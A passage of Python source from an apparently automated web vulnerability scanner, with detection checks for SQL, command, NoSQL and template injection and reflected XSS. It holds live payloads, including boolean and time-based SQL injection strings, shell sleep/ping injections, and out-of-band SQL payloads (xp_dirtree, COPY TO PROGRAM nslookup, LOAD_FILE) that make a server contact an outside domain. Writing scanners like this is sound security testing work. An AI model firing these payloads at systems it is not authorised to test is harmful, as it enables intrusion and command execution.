                link[q] = clone
                while p != -1 and nxt[p].get(ch) == q:
                    nxt[p][ch] = clone
                    p = link[p]
                q = clone
            link[cur] = q
        last = cur
    best = (0, 0, 0)
    state = size = 0
    for i, ch in enumerate(a):
        while state and ch not in nxt[state]:
            state = link[state]
            size = length[state]
        if ch in nxt[state]:
            state = nxt[state][ch]
            size += 1
        if size > best[2]:
            best = (i - size + 1, first[state] - size + 1, size)
    return best


def _nearly_equal(x: str, y: str) -> bool:
    """``SequenceMatcher(None, x, y, autojunk=False).ratio() > 0.97``, the same answer. difflib needs seconds for
    8000 characters of low variety (0/1 data, padding), and the engine serves nothing else meanwhile."""
    total = len(x) + len(y)
    if 2.0 * sum((Counter(x) & Counter(y)).values()) / total <= 0.97:
        return False
    matched = lost = 0            # characters in common blocks (per side) / surely in none (both sides)
    todo = [(x, y)]
    while todo:
        a, b = todo.pop()
        i, j, n = _longest_common(a, b) if a and b else (0, 0, 0)
        if not n:
            lost += len(a) + len(b)
        else:
            matched += n
            todo += [(a[:i], b[:j]), (a[i + n:], b[j + n:])]
        if 2.0 * matched / total > 0.97:
            return True
        if (total - lost) / total <= 0.97:
            return False
    return False


def similar(a: Resp, b: Resp, payloads: tuple[str, ...] | list[str] = ()) -> bool:
    """Same status and (nearly) the same body. ``payloads`` are removed from both
    bodies first, so a page that echoes the injected value does not look changed."""
    if a.status != b.status:
        return False
    ta, tb = (strip_reflections(a.text, payloads), strip_reflections(b.text, payloads)) if payloads \
        else (a.text, b.text)
    x, y = ta[:8000], tb[:8000]
    if ta == tb:
        return True
    la, lb = len(ta), len(tb)
    if max(la, lb) and abs(la - lb) / max(la, lb) > 0.05:
        return False
    return _nearly_equal(x, y)


_HTML_TYPES = ("text/html", "application/xhtml+xml", "image/svg+xml")


def html_type(ctype: str) -> bool:
    """A Content-Type a browser renders as markup that runs scripts (HTML, XHTML, SVG). An echo in JSON or plain
    text is not XSS."""
    return ctype.split(";", 1)[0].strip().lower() in _HTML_TYPES


def not_rendered(status: Optional[int], headers) -> bool:
    """A browser never draws this body: a 3xx with a Location (it follows the redirect) or a
    ``Content-Disposition`` that is not surely shown in the page (it downloads ``attachment`` and any type it does not
    know: EVERY such header must be ``inline``, empty or only a parameter), or a status without a page (204, 205, 304,
    407). A 300 without Location counts as rendered. ``headers`` is a list of (name, value) pairs, names
    case-insensitive."""
    pairs = [(str(k).lower(), str(v).strip()) for k, v in headers or []]
    if status is not None and (int(status) in (204, 205, 304, 407)
                               or 300 <= int(status) < 400 and dict(pairs).get("location")):
        return True
    shown = re.compile(r"""(?:inline\s*|[\w.*-]+\s*=(?:\s*"[^"]*"\s*|[^",;]*))?(?:;|\Z)""", re.I | re.A)
    return any(k == "content-disposition" and not shown.match(v) for k, v in pairs)


def _not_markup(r: Resp) -> bool:
    """The response declares a non-markup type (no Content-Type at all: the browser may sniff, so not ruled out), or
    a browser would not draw it at all (redirect, download)."""
    ct = r.header("content-type")
    return (bool(ct) and not html_type(ct)) or not_rendered(r.status, r.headers)


# Values that change on every request: long hex / base64-like tokens (CSRF, nonces, ids) and numbers (timestamps).
# A 20+ character run counts as a token when it has a digit or a lower-to-upper case change: a random alphanumeric
# token without any digit (about 1 in 280 for 32 characters) is still a token, a long plain word is not.
_DYNAMIC = re.compile(r"[0-9A-Fa-f]{16,}|([A-Za-z0-9+/_-]{20,}={0,2})|\d+")
_HEX_RUN = re.compile(r"[0-9A-Fa-f]{16,}")
_TOKENISH = re.compile(r"\d|[a-z][A-Z]")
_CHUNK = re.compile(r"(<[^<>]*>)|\n|(?<=[,{}\[\]])")


def _mask_one(m: re.Match) -> str:
    run = m.group(1)
    if run is None or _TOKENISH.search(run):
        return "\x00"
    return _HEX_RUN.sub("\x00", run)      # a plain long word: only a hex run inside it is masked (as before)


def mask_dynamic(text: str) -> str:
    return _DYNAMIC.sub(_mask_one, text)


def chunks(text: str) -> list[str]:
    """``text`` cut into tags, text runs, lines and JSON items (stripped, empty ones dropped)."""
    return [t.strip() for t in _CHUNK.split(text) if t and t.strip()]


async def _bool_same(c: "Ctx") -> Callable[[Resp, Resp, list], bool]:
    """The "same answer" test of the boolean checks. When the baseline is byte-stable (or stable once dynamic values
    are masked) two answers are the same only if they are equal after removing the payload echoes: a small but real
    difference (a "Welcome back" line on a large page) counts. Otherwise the loose ``similar``.
    Two equal baselines do not prove a page is stable (a tip picked from 6 repeats once in 6): ``_bool_repeats``
    checks a hit again."""
    if c.baseline2 is None:
        c.baseline2 = await c.send(c.base.url, list(c.base.headers), c.base.body)
    b1, b2 = c.baseline, c.baseline2
    if b2.error or b1.status != b2.status:
        return similar
    if b1.text == b2.text:
        norm: Callable[[str], str] = lambda t: t  # noqa: E731
    elif mask_dynamic(b1.text) == mask_dynamic(b2.text):
        norm = mask_dynamic
    else:
        return similar

    def same(a: Resp, b: Resp, payloads: list) -> bool:
        return a.status == b.status and norm(strip_reflections(a.text, payloads)) == \
            norm(strip_reflections(b.text, payloads))
    return same


# A boolean hit is sent again with fresh values, eight true and eight false conditions (a page that shows one of two
# versions at random fits 1 time in 65536). The order never alternates for long, so a page that takes turns between two
# versions does not fit either.
_REPEAT_ORDER = tuple(c == "T" for c in "FTTFTFFTTFFTFTTF")
_REPEAT_MIN = 4               # right answers per side needed for a "firm" finding


def _fresh_values(digits: bool) -> tuple[str, str]:
    """Two different values for a repeated condition: single digits, or two consonants (no word)."""
    if digits:
        a, b = random.sample("123456789", 2)
        return a, b
    a = "".join(random.sample("bcdfghjkmnpqrstvwxz", 2))
    return a, a[::-1]


def _echoes(ip: "InsertionPoint", *values: str) -> list[str]:
    """What to take out of a page before comparing it, when ``values`` were sent in place of ``ip.value``: what was
    added, or the values and then the old one."""
    if ip.value and all(v.startswith(ip.value) for v in values):
        return [v[len(ip.value):] for v in values]
    return [*values, ip.value]


async def _bool_repeats(c: "Ctx", ip: "InsertionPoint", form: str | Callable[[bool], str], base_side: bool, same,
                        other: tuple[str, Resp]) -> Optional[str]:
    """Does a boolean hit hold when it is sent again? ``form`` holds ``{a}`` and ``{b}`` (true when equal) and is
    added to the value, or gives the whole value for a condition (``other`` then has a whole value too);
    ``base_side`` is the condition that answers like the baseline; ``other`` is (payload, answer) of the other one.
    The confidence, or None: the difference was the page's own noise.

    Only an answer that is one of the two pages of the hit counts. Anything else (a block or captcha page, a login
    redirect, a stray 500, another tip of the day) says nothing about the condition. The hit is dropped when more than
    1 in 8 of the answers that count are the page of the opposite condition: a page that changes by chance or in turns
    gets about half of them wrong. Fewer misfits, or too few answers that count, make it tentative."""
    right, wrong = {True: 0, False: 0}, 0
    for cond in _REPEAT_ORDER:
        if callable(form):
            value = form(cond)
            echoes, all_echoes = _echoes(ip, value), _echoes(ip, value, other[0])
        else:
            a, b = _fresh_values("'" not in form)
            payload = form.format(a=a, b=a if cond else b)
            value, echoes, all_echoes = ip.value + payload, [payload], [payload, other[0]]
        r = await c.attack(ip, value)
        if r.error:
            continue
        like_base, like_other = same(r, c.baseline, echoes), same(r, other[1], all_echoes)
        if like_base == like_other:
            continue
        if like_base == (cond == base_side):
            right[cond] += 1
        else:
            wrong += 1
    if wrong * 8 > wrong + sum(right.values()):
        return None
    return "firm" if not wrong and min(right.values()) >= _REPEAT_MIN else "tentative"


def _repeat_note(confidence: str, how: str = "with fresh values") -> str:
    return (f"; repeated {how}" if confidence == "firm"
            else "; candidate, confirm manually: some repeats gave an unclear or a contrary answer")


# -- the scan context --------------------------------------------------------------------
@dataclass
class Ctx:
    base: Base
    send: Callable[[str, list, bytes], Awaitable[Resp]]
    report: Callable[..., None]
    oast_new: Callable[[str], Optional[str]]
    baseline: Resp
    stable: bool
    sleep_s: int = 5
    baseline2: Optional[Resp] = None  # a second baseline answer: the page's own noise (sent on demand if None)
    time_checks: bool = True
    timing_base: float = 0.0          # median baseline latency (s), set before timing checks
    # Renders a URL in headless Chromium and returns the page text (None: no browser).
    render: Optional[Callable[[str], Awaitable[Optional[str]]]] = None
    log: Callable[[str], None] = lambda _line: None
    found: set[tuple[str, str]] = field(default_factory=set)      # (insertion point label, issue type) reported so far

    async def attack(self, ip: InsertionPoint, value: str, raw: bool = False) -> Resp:
        url, headers, body = build(self.base, ip, value, raw)
        return await self.send(url, headers, body)

    async def send_body(self, body: bytes, cleanup: bool = False) -> Resp:
        """The base request with another body (everything else, scope and pacing included, as is). ``cleanup``: it
        undoes a change of the server's state, so it is sent even after the scan was cancelled."""
        more = {"cleanup": True} if cleanup else {}
        return await self.send(self.base.url, list(self.base.headers), body, **more)


def _snippet(text: str, needle: str, pad: int = 80) -> str:
    i = text.find(needle)
    if i < 0:
        return ""
    return text[max(0, i - pad): i + len(needle) + pad]


# -- checks -------------------------------------------------------------------------------
# Syntax errors of LDAP / XPath libraries. Only texts that name the library or its own error class: "unbalanced
# parenthesis" is a regex error too, "Bad search filter" and "search filter is invalid" are what any search page may
# say (so they need the library's words around them), and "XPATH syntax error" is MySQL's (EXTRACTVALUE).
LDAP_ERRORS = re.compile(
    r"InvalidSearchFilterException|LDAPInvalidFilterError|FilterSyntaxInvalidError|\bldap\.FILTER_ERROR\b|"
    r"\bldap_\w+(?:\(\))?: [^<>\n]{0,40}Bad search filter|-7\b[^<>\n]{0,30}Bad search filter|"
    r"\bBad search filter \(-7\)|\bLDAP Result Code 201\b|"
    r"\bThe \([^<>\n]{1,300} search filter is invalid|\bLdapException: [^<>\n]{0,40}search filter is invalid")
XPATH_ERRORS = re.compile(
    r"XPath(?:Expression|Eval|Syntax|Parser)?(?:Exception|Error)\b|\bXPath::SyntaxError\b|\bXPST0003\b|"
    r"\bxmlXPath(?:Comp|Eval)\w*:|SimpleXMLElement::xpath\(\)|DOMXPath::(?:query|evaluate)\(\)|"
    r"SyntaxError: invalid predicate|\bTransformerException: (?:misquoted literal|Extra illegal tokens)")
_XPATH_NAMED = re.compile(r"XPath\b|\bxpath\(")      # no proof, but enough not to call it SQL


def _other_language(c: "Ctx", text: str) -> bool:
    """An LDAP or XPath library complains here: not SQL, not MongoDB. Words the page always shows (a menu with "XPath
    tutorial") say nothing."""
    usual = "\n".join(b.text for b in (c.baseline, c.baseline2) if b is not None)
    return any(m.group() not in usual for rx in (XPATH_ERRORS, LDAP_ERRORS, _XPATH_NAMED) for m in rx.finditer(text))


def _is_5xx(r: Optional[Resp]) -> bool:
    return r is not None and not r.error and r.status is not None and 500 <= r.status <= 599


async def _sqli_quote_parity(c: Ctx, ip: InsertionPoint, r_quote: Optional[Resp]) -> bool:
    """Candidate only: ``'`` → 5xx, ``''`` → the baseline status, twice over, and a
    non-quote suffix keeps the baseline status. Costs nothing unless ``'`` already gave 5xx."""
    bs = c.baseline.status
    if bs is None or c.baseline.error or 500 <= bs <= 599 or not _is_5xx(r_quote):
        return False
    if (ip.label, "xpathi") in c.found or (ip.label, "ldapi") in c.found or _other_language(c, r_quote.text):
        return False                       # the quote breaks an XPath expression, not SQL
    one, two = ip.value + "'", ip.value + "''"
    r2 = await c.attack(ip, two)
    if r2.error or r2.status != bs:
        return False
    r1b = await c.attack(ip, one)          # repeated: a flaky server is not a finding
    if not _is_5xx(r1b):
        return False
    r2b = await c.attack(ip, two)
    if r2b.error or r2b.status != bs:
        return False
    ctl = ip.value + "".join(random.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(random.choice((2, 3))))
    rc = await c.attack(ip, ctl)           # 500 on any odd suffix (int("1x")) is not SQL injection
    if rc.error or rc.status != bs:
        return False
    c.report("sqli", ip, one,
             f"candidate, confirm manually: quote parity changes the status (`{one}` → {r1b.status}, "
             f"`{two}` → {r2b.status}, twice; control `{ctl}` → {rc.status}); no SQL error text seen "
             f"(conditional-error SQL injection?)", r1b, "tentative")
    return True


async def check_sqli(c: Ctx, ip: InsertionPoint) -> None:
    base_err = passive.SQL_ERRORS.search(c.baseline.text)
    r_quote: Optional[Resp] = None
    for q in ("'", '"', "\\"):
        r = await c.attack(ip, ip.value + q)
        if q == "'":
            r_quote = r
        m = passive.SQL_ERRORS.search(r.text)
        if m and not base_err:
            c.report("sqli", ip, ip.value + q, f"error-based: {_snippet(r.text, m.group(0))}", r, "firm")
            return
    # boolean-based (needs a stable page)
    if c.stable:
        same = await _bool_same(c)
        pairs_str = [("' AND '1'='1", "' AND '1'='2"), ("' AND 'bw'='bw", "' AND 'bw'='wb")]
        pairs_num = [(" AND 1=1", " AND 1=2"), (" AND 7>3", " AND 7<3")]
        # LIKE '%value%': the literal goes on with %, which only LIKE takes for "anything"
        pairs_like = [("%' AND '1' LIKE '1", "%' AND '1' LIKE '2"), ("%' AND 'bw' LIKE 'bw", "%' AND 'bw' LIKE 'wb")]
        in_like = False               # inside LIKE '%value%' both sides of pairs_str are false: one page, not the baseline
        for pairs in ([pairs_str, pairs_num] if ip.value.lstrip("-").isdigit() else [pairs_str]) + [pairs_like]:
            if pairs is pairs_like and not in_like:
                break
            confirmed, last = 0, None
            pl = [x for pair in pairs for x in pair]
            for t, f in pairs:
                rt = await c.attack(ip, ip.value + t)
                if pairs is pairs_like and not same(rt, c.baseline, [t, f]):
                    break                           # the false side cannot make it a hit
                rf = await c.attack(ip, ip.value + f)
                if pairs is pairs_str:
                    in_like = not same(rt, c.baseline, [t, f]) and same(rf, rt, [t, f])
                # every false answer alike: a one-off change of the page is not a false condition
                if (same(rt, c.baseline, [t, f]) and not same(rf, c.baseline, [t, f])
                        and not same(rf, rt, [t, f]) and (last is None or same(rf, last[3], pl))):
                    confirmed += 1
                    last = (t, f, rt, rf)
                else:
                    break
            sure = None
            if confirmed == len(pairs):
                t, f, rt, rf = last
                form = ("' AND '{a}'='{b}" if pairs is pairs_str else "%' AND '{a}' LIKE '{b}" if pairs is pairs_like
                        else " AND {a}={b}")
                sure = await _bool_repeats(c, ip, form, True, same, (f, rf))
            if sure:
                c.report("sqli", ip, ip.value + t,
                         f"boolean-based: '{t}' → same as baseline ({rt.status}, {len(rt.text)} B); "
                         f"'{f}' → different ({rf.status}, {len(rf.text)} B){_repeat_note(sure)}", rf, sure)
                return
    # conditional errors: a generic 500 page on an odd number of quotes, no SQL text
    await _sqli_quote_parity(c, ip, r_quote)
    # (time-based: check_sqli_time, run later on its own)
    # out-of-band
    dom = c.oast_new(f"sqli {ip.label}")
    if dom:
        for p in (f"'||(SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE root [ <!ENTITY % r SYSTEM \"http://{dom}/\"> %r;]>'),'/l') FROM dual)--",
                  f"';exec master..xp_dirtree '//{dom}/a'--",
                  f"';copy (select '') to program 'nslookup {dom}'--",
                  f"' AND LOAD_FILE('\\\\\\\\{dom}\\\\a')-- -"):
            await c.attack(ip, ip.value + p)


# -- time-based checks --------------------------------------------------------------------
# "{N}" is the delay in seconds, "{N1}" the delay + 1 (ping counts), "{MS}" milliseconds.
# Our own constants.
SQLI_TIME_FORMS = ("'||pg_sleep({N})--", "' AND SLEEP({N})-- -", "'; WAITFOR DELAY '0:0:{N}'--",
                   "'||dbms_pipe.receive_message(('a'),{N})--", "' AND (SELECT {N} FROM (SELECT SLEEP({N}))x)-- -")
SQLI_TIME_FORMS_NUM = (" AND SLEEP({N})", ";SELECT pg_sleep({N})--")
CMDI_TIME_FORMS = ("||ping -c {N1} 127.0.0.1||", ";sleep {N};", "|sleep {N}", "$(sleep {N})", "`sleep {N}`",
                   "&& sleep {N} &&", "& ping -n {N1} 127.0.0.1 &", "'|sleep {N}|echo '")
NOSQLI_TIME_FORMS = ("';sleep({MS});'", "'||sleep({MS})||'", "' && sleep({MS}) && '1'=='1")
TIMING_SAMPLES = 5            # baseline requests that measure the target's own jitter
TIMING_NOISE_RATIO = 0.25     # skip timing when the jitter exceeds this share of the short delay


def _fill(form: str, n: int) -> str:
    return form.replace("{N1}", str(n + 1)).replace("{N}", str(n)).replace("{MS}", str(n * 1000))


def timing_delays(sleep_s: int) -> tuple[int, int]:
    """(long, short) delays: the second, shorter one must scale with the first."""
    return sleep_s, max(1, sleep_s // 2)


def timing_too_noisy(samples: list[float], sleep_s: int) -> bool:
    return max(samples) - min(samples) > TIMING_NOISE_RATIO * timing_delays(sleep_s)[1]


def _delay_fits(delta: float, n: int) -> bool:
    return 0.85 * n <= delta <= 2 * n + 3


async def _timed(c: Ctx, ip: InsertionPoint, form: str) -> Optional[str]:
    """Long delay seen, the 0-second control is fast, and a shorter delay scales with
    it → evidence text; else None. Latencies are measured against ``c.timing_base``."""
    n1, n2 = timing_delays(c.sleep_s)
    r1 = await c.attack(ip, ip.value + _fill(form, n1))
    d1 = r1.elapsed - c.timing_base
    if r1.error or not _delay_fits(d1, n1):
        return None
    r0 = await c.attack(ip, ip.value + _fill(form, 0))
    d0 = r0.elapsed - c.timing_base
    if r0.error or d0 >= 0.85 * n2:
        return None
    r2 = await c.attack(ip, ip.value + _fill(form, n2))
    d2 = r2.elapsed - c.timing_base
    if r2.error or not _delay_fits(d2, n2) or d1 - d2 < 0.5 * (n1 - n2):
        return None
    return (f"time-based: {n1}s → +{d1:.1f}s, {n2}s → +{d2:.1f}s, 0s control +{d0:.1f}s "
            f"(baseline median {c.timing_base:.2f}s)")


async def check_sqli_time(c: Ctx, ip: InsertionPoint) -> None:
    forms = SQLI_TIME_FORMS + (SQLI_TIME_FORMS_NUM if ip.value.lstrip("-").isdigit() else ())
    for form in forms:
        ev = await _timed(c, ip, form)
        if ev:
            p = ip.value + _fill(form, c.sleep_s)
            r = await c.attack(ip, p)
            c.report("sqli", ip, p, ev, r, "firm")
            return


async def check_cmdi_time(c: Ctx, ip: InsertionPoint) -> None:
    for form in CMDI_TIME_FORMS:
        ev = await _timed(c, ip, form)
        if ev:
            p = ip.value + _fill(form, c.sleep_s)
            r = await c.attack(ip, p)
            c.report("cmdi", ip, p, ev, r, "firm")
            return


async def check_nosqli_time(c: Ctx, ip: InsertionPoint) -> None:
    """MongoDB ``$where`` JavaScript ``sleep(ms)``: same sequential / control / proportional gate."""
    for form in NOSQLI_TIME_FORMS:
        ev = await _timed(c, ip, form)
        if ev:
            p = ip.value + _fill(form, c.sleep_s)
            r = await c.attack(ip, p)
            c.report("nosqli", ip, p, ev, r, "firm")
            return


TIME_CHECK_FUNCS = {"sqli": check_sqli_time, "cmdi": check_cmdi_time, "nosqli": check_nosqli_time}


# -- reflected XSS: where does the reflection land? ---------------------------------------
_URL_ATTRS = frozenset({"href", "src", "action", "formaction", "data", "poster", "background",
                        "srcdoc", "xlink:href"})


def xss_context(text: str, pos: int) -> XssCtx:
    """Parsing context of ``text`` at ``pos`` (the whole page is read up to there, see ``htmlread``)."""
    return contexts(text, [pos])[0]


_MAX_ECHOES = 1000             # occurrences of a probe in one page that are looked at


def _starts(text: str, needle: str, limit: int = _MAX_ECHOES) -> list[int]:
    return [m.start() for m in islice(re.finditer(re.escape(needle), text), limit)]


def describe_xss_context(c: XssCtx) -> str:
    if c.doubt:
        return f"{describe_xss_context(replace(c, doubt=''))} ({c.doubt})"
    if c.js_doubt:
        return f"{describe_xss_context(replace(c, js_doubt=''))} (the JS around it proves nothing: {c.js_doubt})"
    if c.kind == "cdata":
        return "a CDATA section inside <svg> or <math>"
    if c.kind == "html":
        return "an HTML text node"
    if c.kind == "comment":
        return "an HTML comment"
    if c.kind == "rawtext":
        return f"the raw text of a <{c.tag}> element" + " that is not run as JS" * (c.tag == "script")
    if c.kind == "attr":
        if c.tag == "<":
            return "the name of a tag"
        name = f"the {c.attr} attribute" if c.attr else "an end tag" if c.tag else "a tag"
        return f"a {c.quote}-quoted value of {name}" if c.quote else f"an unquoted value of {name}"
    if c.quote in ("//", "/*"):
        return "a JS comment inside <script>"
    return f"a {c.quote}-quoted JS string inside <script>" if c.quote else "JS code inside <script>"


def xss_breakout_hint(c: XssCtx) -> str:
    """An example marker suffix that leaves context ``c`` (the scanner's first probe for it)."""
    return _xss_probes(c, "zq")[0][0]


_BREAK_CHARS = "<>\"'`{/\n\r"


def reflection_breaks_out(text: str, marker: str, limit: int = 10, runs: bool = False) -> tuple[bool, list[XssCtx]]:
    """Whether a verbatim occurrence of ``marker`` in ``text`` changes how the page is parsed: the context
    (kind, open quote, raw-text element) at some point inside the marker differs from the context where it
    starts. A quote in a text node or in a value quoted with the other quote, a < inside <textarea>/<title>/
    <style> or a JS string, an escaped quote in a JS string: no change, so the echo proves nothing. Moving
    only into an HTML or JS comment does not count either. Returns (breaks, contexts the marker starts in).
    ``runs`` (the reflection proof): a marker that starts in page text must also bring something that runs script
    (``_brings_script``): a sanitizer may let <b> through on purpose."""
    n = len(marker)
    ks = [0, *sorted({n} | {j + d for j, ch in enumerate(marker) if ch in _BREAK_CHARS for d in (1, 2) if j + d <= n})]
    starts = _starts(text, marker, limit)
    at = contexts(text, [i + k for i in starts for k in ks])
    seen: list[XssCtx] = []
    for i in range(0, len(at), len(ks)):
        c0 = at[i]
        if c0 not in seen:
            seen.append(c0)
        for c in at[i + 1:i + len(ks)]:
            if c0.doubt or c.doubt or _place(c) == _place(c0):
                continue
            if c.kind == c0.kind == "script" and (c0.js_doubt or c.js_doubt):
                continue
            if c.kind == "comment" or (c.kind == "script" and c.quote in ("//", "/*")):
                continue
            if runs and _place(c0)[0] == "html" and not _brings_script(text, starts[i // len(ks)], marker):
                break
            return True, seen
    return False, seen


_EVENT_ATTR = re.compile(r"on[a-z]{3,}")
_SCRIPT_SRC = re.compile(r"<script[\s/][^>]*?\bsrc\s*=\s*[\"']?[^\s\"'>]", re.I)


def _brings_script(text: str, start: int, marker: str) -> bool:
    """The occurrence of ``marker`` at ``start`` holds a <script> that is run, or a tag with a filled event handler."""
    at = contexts(text, range(start, start + len(marker) + 1))
    for k, c in enumerate(at):
        if c.doubt:
            continue
        if c.kind == "script" and not c.js_doubt:
            return True
        if c.kind == "attr" and _EVENT_ATTR.fullmatch(c.attr) and marker[k:k + 1].isalnum():
            return True
    return any(at[m.start()].kind == "html" and not at[m.start() + 1].doubt and loads_script(text, start + m.start() + 1)
               for m in _SCRIPT_SRC.finditer(marker))


def _place(c: XssCtx) -> tuple[str, str, str]:
    """What must change for a breakout. Attributes of an end tag do nothing: it counts as the text around it. So does a
    CDATA section: behind ]]> it takes a tag to change something."""
    if c.kind == "cdata" or (c.kind == "attr" and c.tag == "/"):
        return "html", "", ""
    return c.kind, c.quote, "" if c.kind == "script" else c.tag


def _xss_contexts(text: str, canary: str) -> list[XssCtx]:
    return list(dict.fromkeys(contexts(text, _starts(text, canary))))


def _xss_probes(c: XssCtx, mark: str) -> list[tuple[str, str, bool]]:
    """(payload suffix, literal that must come back, whether it must sit in the same quote)."""
    if c.kind == "html":
        return [(f"<{mark}>", f"<{mark}>", False)]
    if c.kind == "comment":
        return [(f"--><{mark}>", f"--><{mark}>", False)]
    if c.kind == "rawtext":
        return [(f"</{c.tag}><{mark}>", f"</{c.tag}><{mark}>", False)]
    if c.kind == "cdata":
        return [(f"]]><{mark}>", f"]]><{mark}>", False)]
    if c.kind == "attr" and c.tag == "/":        # inside an end tag: another attribute there does nothing
        return [(f"{c.quote}><{mark}>", f"{c.quote}><{mark}>", True)]
    if c.kind == "attr":
        if c.quote:
            return [(f"{c.quote} {mark}=1", f"{c.quote} {mark}=1", True)]
        return [(f" {mark}=1", f" {mark}=1", True), (f"><{mark}>", f"><{mark}>", True)]
    # script
    out = "]]>" if c.tag == "cdata" else "</script>"
    probes = [(f"{out}<{mark}>", f"{out}<{mark}>", False)]
    if c.quote == "/*":                   # inside a JS block comment
        probes.insert(0, (f"*/;{mark}(1);/*", f"*/;{mark}(1);", True))
    elif c.quote == "//":                 # inside a JS line comment: only a raw newline ends it
        probes.insert(0, (f"\n;{mark}(1);", f"\n;{mark}(1);", True))
    elif c.quote:
        if c.quote == "`":
            probes.insert(0, (f"${{{mark}}}", f"${{{mark}}}", True))
        probes.insert(0, (f"{c.quote}-{mark}-{c.quote}", f"{c.quote}-{mark}", True))
        # a page that puts a backslash before a quote but not before a backslash: it escapes ours, and the quote closes
        probes.append((f"\\{c.quote}-{mark}//", f"\\\\{c.quote}-{mark}", True))
    else:
        probes.insert(0, (f";{mark}(1);", f";{mark}(1);", True))
    return probes


def _found_in_context(text: str, literal: str, c: XssCtx, same_quote: bool) -> list[XssCtx]:
    """The contexts at which ``literal`` occurs that are ``c`` (kind and element, and quote if asked)."""
    return [at for at in contexts(text, _starts(text, literal))
            if at.kind == c.kind and at.tag == c.tag and (not same_quote or at.quote == c.quote)]


def _tentative(c: XssCtx) -> Optional[str]:
    if c.kind == "attr" and c.attr.startswith("on"):
        return f"reflected inside the {c.attr} event handler"
    if c.kind == "attr" and c.attr in _URL_ATTRS:
        return f"reflected inside the {c.attr} attribute"
    if c.kind == "script" and not c.quote:
        return "reflected into script code"
    return None


# The elements on which a browser runs a javascript: URL in this attribute (tried in Chromium 2026-12-24). Not <object>
# and <embed>: Chromium loads nothing there. Any other place stays a candidate.
_URL_RUNS = {"href": {"a", "area"}, "xlink:href": {"a"}, "action": {"form"}, "formaction": {"button", "input"},
             "src": {"iframe", "frame"}}
_START_TAG = re.compile(r"<([A-Za-z][^\s/>]*)")


def _runs_as_url(text: str, url: str, attr: str) -> bool:
    """Whether ``url`` (a javascript: URL) is somewhere in the page the whole value of ``attr``, not a part of its path
    or query (href="/x?q=..."), on an element that runs it. The page is read three times, however often it echoes."""
    starts = _starts(text, url)
    found = []                                     # where the "=" of such an attribute stands
    for i, at in zip(starts, contexts(text, starts)):
        if at.kind == "attr" and at.attr == attr and not at.doubt:
            low = max(0, i - 100)
            if m := re.search(rf"=\s*{at.quote}\s*\Z", text[low:i]):
                found.append(low + m.start())
    # in an unquoted value the "=" may be one of the value itself: href=/x?q=...
    found = [eq for eq, at in zip(found, contexts(text, found)) if not at.attr]
    # the element: the nearest <name before it that is a tag, not a part of another attribute's value
    near = {eq: [t.start() + 1 for t in _START_TAG.finditer(text, max(0, eq - 4000), eq)][-20:] for eq in found}
    places = sorted({p for ps in near.values() for p in ps})
    tags = {p for p, at in zip(places, contexts(text, places)) if at.tag == "<"}
    for eq, ps in near.items():
        p = next((p for p in reversed(ps) if p in tags), None)
        name = _START_TAG.match(text, p - 1)[1].lower() if p else ""
        if name in _URL_RUNS.get(attr, ()):
            return True
    return False


async def check_xss(c: Ctx, ip: InsertionPoint) -> None:
    canary = "bw" + _rand(8)
    r = await c.attack(ip, ip.value + canary)
    # a page that prints the value in capitals: tags, attributes and handlers work in capitals too
    case = str.upper if canary not in r.text and canary.upper() in r.text else str
    canary = case(canary)
    if canary not in r.text or _not_markup(r):
        return
    if r.text.count(canary) > _MAX_ECHOES:
        c.log(f"{ip.label} (xss): the value is echoed more than {_MAX_ECHOES} times, only the first {_MAX_ECHOES} "
              f"places are tested: {c.base.url}")
    tentative: Optional[tuple[str, Resp]] = None
    probed: set[tuple[str, str, str]] = set()        # places that take the same probes: one round for all of them
    for ctx in _xss_contexts(r.text, canary):
        place = ctx.kind, ctx.tag, ctx.quote
        probes = [] if place in probed else _xss_probes(ctx, "bwx" + _rand(5))
        probed.add(place)
        for suffix, literal, same_quote in probes:
            suffix, literal = case(suffix), case(literal)
            payload = ip.value + canary + suffix
            rr = await c.attack(ip, payload)
            # canary + literal contiguous: an escape inserted between them (\' in a JS
            # string) or any encoding breaks the match.
            found = _found_in_context(rr.text, canary + literal, ctx, same_quote)
            doubts = [at.doubt or (at.js_doubt if same_quote else "") for at in found]
            if found and all(doubts):
                tentative = tentative or (f"the probe came back unencoded, but {doubts[0]}", rr)
            elif found:
                where = ctx.kind + (f" ({ctx.attr})" if ctx.attr else "") + (f" quote {ctx.quote}" if ctx.quote else "")
                c.report("xss", ip, payload, f"context: {where}; probe returned unencoded in the same context: "
                         f"{_snippet(rr.text, literal, 60)}", rr, "firm")
                return
        if ctx.kind == "attr" and ctx.attr in _URL_ATTRS - {"srcdoc"}:
            # The value may *be* the URL: try a javascript: URL as the whole value.
            js = case(f"javascript:bwx{_rand(5)}(1)")
            rr = await c.attack(ip, js)
            if _runs_as_url(rr.text, js, ctx.attr):
                c.report("xss", ip, js, f"context: {ctx.attr} attribute value is the injected javascript: URL: "
                         f"{_snippet(rr.text, js, 60)}", rr, "firm")
                return
        why = _tentative(ctx)
        if why and tentative is None:
            tentative = (why, r)
    if tentative:
        c.report("xss", ip, ip.value + canary, f"{tentative[0]}; no breakout confirmed, check by hand: "
                 f"{_snippet(tentative[1].text, canary, 60)}", tentative[1], "tentative")


def _number_regex(n: int) -> re.Pattern:
    """``n`` as a template may print it: plain, or with one separator between groups of three digits (FreeMarker's
    default for ``${...}``)."""
    first, *rest = f"{n:,}".split(",")
    return re.compile(first + "(?P<sep>[,. '\u2019\u00a0\u202f]?)" + "(?P=sep)".join(rest))


async def check_ssti(c: Ctx, ip: InsertionPoint) -> None:
    a, b = random.randint(1000, 9999), random.randint(1000, 9999)
    prod = _number_regex(a * b)
    if prod.search(c.baseline.text):
        return
    for tpl in ("{{%d*%d}}", "${%d*%d}", "<%%= %d*%d %%>", "#{%d*%d}", "*{%d*%d}", "${{%d*%d}}",
                "}}{{%d*%d}}", "{%%print(%d*%d)%%}", "@(%d*%d)"):
        p = tpl % (a, b)
        for val in (ip.value + p, p):
            r = await c.attack(ip, val)
            if m := prod.search(r.text):
                c.report("ssti", ip, val, f"'{p}' evaluated to {m[0]}: {_snippet(r.text, m[0], 60)}", r, "firm")
                return


# -- NoSQL injection (MongoDB) -------------------------------------------------------------
MONGO_ERRORS = re.compile(
    r"(?i)MongoError|MongoServerError|MongoParseError|MongoDB|BSONError|\bBSON\b|"
    r"\$where\b|\$regex requires|unknown (?:top level )?operator|"
    r"can't canonicalize query|JSInterpreterFailure|\bBadValue\b")
